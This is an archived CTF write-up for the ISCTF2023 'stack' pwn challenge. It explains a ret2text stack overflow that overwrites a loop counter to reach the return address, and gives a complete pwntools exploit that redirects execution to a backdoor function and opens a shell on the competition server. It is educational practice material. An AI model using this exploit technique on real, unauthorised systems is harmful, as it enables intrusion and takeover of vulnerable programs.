---
title: isctf2023 - stack
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/12/01/stack
published_at: '2023-12-01'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:db595090484880dd99e56e0b6b774d557ce8700c8fac05d04b63e87b86bac852
---

> **原文标题**：isctf2023 - stack
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/12/01/stack>
> **发布日期**：2023-12-01 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件分析

NX on, PIE off, Canary off, RELRO off
ghidra分析为64位程序

## 解题思路

最简单的ret2text，程序中存在后门函数，栈溢出空间自定，
只要注意xmm寄存器要求的栈平衡

还有一点是这道题中迭代器`i`在buf之上，在覆写时会覆盖到，
可以借机将其覆写为0x27，跳至栈上返回地址处

## EXPLOIT

```iseeu
from pwn import *
def payload(lo):
    global sh
    if lo:
        sh = process('./stack')
    else:
        sh = remote('43.249.195.138', 21935)
    if lo & 0b10:
        gdb.attach(sh)
    sh.sendline(b'1600') # read size
    retAddr = 0x4012e5
    backdoor = 0x4012e6

    # payload, when reading '\x27' modifies the counter, skip to retAddr
    sh.sendline(b'0'*28 + b'\x27' + p64(retAddr) + p64(backdoor)) # add a ret to keep rsp balance
    sh.interactive()

payload(0)
```

Done.
